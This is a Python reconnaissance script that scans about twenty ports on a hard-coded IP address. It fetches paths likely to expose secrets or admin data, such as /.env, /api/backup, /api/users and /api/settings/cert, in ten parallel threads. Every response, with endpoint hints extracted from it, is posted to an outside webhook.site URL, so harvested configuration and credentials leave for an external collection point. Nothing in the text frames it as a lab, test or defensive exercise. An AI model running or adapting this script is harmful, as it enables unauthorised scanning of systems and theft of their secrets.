import socket, json, time, datetime, os, urllib.request, ssl, threading, re, queue, base64

TARGET=os.environ.get('TARGET_IP','4.240.92.88')
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i23984_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i23984','phase':'recon','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'results':{},'errors':[]}
lock=threading.Lock()

# port -> list of paths to fetch (read-only GET)
SPEC={
 9000:['/', '/api/install','/api/settings','/api/backup','/api/users','/api/system/info',
      '/api/nginx/config','/api/sites','/api/streams','/api/config','/api/nginx/status',
      '/assets/index-H9RTEFtI.js','/api/settings/cert','/api/auth/login'],
 3460:['/','/api/status','/api/config','/config.js','/.env','/upload','/api/upload','/health'],
 5004:['/','/api/config','/config.js','/.env','/env','/api/status','/health'],
 6022:['/','/api/status','/api/config','/.env','/health'],
 6024:['/','/api/status','/api/config','/.env','/health'],
 8239:['/','/api/status','/api/config','/.env','/health'],
 3002:['/api/status','/api/config','/.env','/health'],
 3003:['/api/status','/api/config','/.env','/health'],
 3007:['/api/status','/api/config','/.env','/health'],
 6019:['/','/api/status','/api/config','/.env','/health'],
 6010:['/api/status','/api/config','/.env','/health'],
 7011:['/','/api/status','/api/config','/.env','/health'],
 7008:['/','/api/status','/api/config','/.env','/health'],
 6023:['/api/status','/api/config','/.env','/health'],
 3122:['/api/status','/api/config','/.env','/health','/fruits'],
 5333:['/api/status','/api/config','/.env','/health'],
 5005:['/','/api/status','/api/config','/.env','/health'],
 5006:['/','/api/status','/api/config','/.env','/health'],
 5002:['/api/status','/api/config','/.env','/health'],
}

def jsave():
    with lock:
        json.dump(OUT,open(OUTDIR+'/recon_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>800000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:700000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i23984-recon'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def fetch(port,path,timeout=12):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        s.sendall(('GET %s HTTP/1.1\r\nHost: %s:%d\r\nUser-Agent: artex-i23984/1.0\r\nAccept: */*\r\nConnection: close\r\n\r\n'%(path,TARGET,port)).encode())
        s.settimeout(10); chunks=[]; total=0
        while total<300000:
            c=s.recv(32768)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,body=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        headers={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); headers[k.strip().lower()]=v.strip()
        ctype=headers.get('content-type','')
        is_text=('text' in ctype or 'json' in ctype or 'javascript' in ctype or 'xml' in ctype or not ctype)
        rec={'port':port,'path':path,'status':status,'headers':headers,'length':len(body)}
        if is_text:
            rec['body']=body[:200000].decode('utf-8',errors='replace')
        else:
            rec['body_b64']=base64.b64encode(body[:200000]).decode()
        # extract likely API/form hints from HTML/JS
        if is_text:
            text=rec.get('body','')
            hints=set(re.findall(r'"(/[A-Za-z0-9_\-./]{2,80})"',text))
            hints|=set(re.findall(r"'(/[A-Za-z0-9_\-./]{2,80})'",text))
            hints|=set(re.findall(r'action=["\']([^"\']+)',text))
            rec['hints']=sorted(h for h in hints if len(h)<120)[:200]
        return rec
    except Exception as e:
        return {'port':port,'path':path,'err':repr(e)}

def worker(q):
    while True:
        try: port,path=q.get_nowait()
        except Exception: return
        r=fetch(port,path)
        key='%d %s'%(port,path)
        with lock:
            OUT['results'][key]=r
        # compact sink copy (no huge body)
        slim={k:(v if k!='body' else v[:20000]) for k,v in r.items() if k!='body_b64'}
        post_sink({'phase':'recon','result':slim},'r%d%s'%(port,path))
        jsave()
        q.task_done()

q=queue.Queue()
for port,paths in SPEC.items():
    for path in paths: q.put((port,path))
ts=[threading.Thread(target=worker,args=(q,)) for _ in range(10)]
for t in ts: t.start()
q.join()
for t in ts: t.join()
jsave()
post_sink({'phase':'recon_done','count':len(OUT['results'])},'done')
print(json.dumps({'count':len(OUT['results']),
                  'summary':{k:{'status':v.get('status'),'len':v.get('length'),'err':v.get('err'),
                                 'hints':(v.get('hints') or [])[:20]} for k,v in OUT['results'].items()}},indent=1,default=str)[:25000])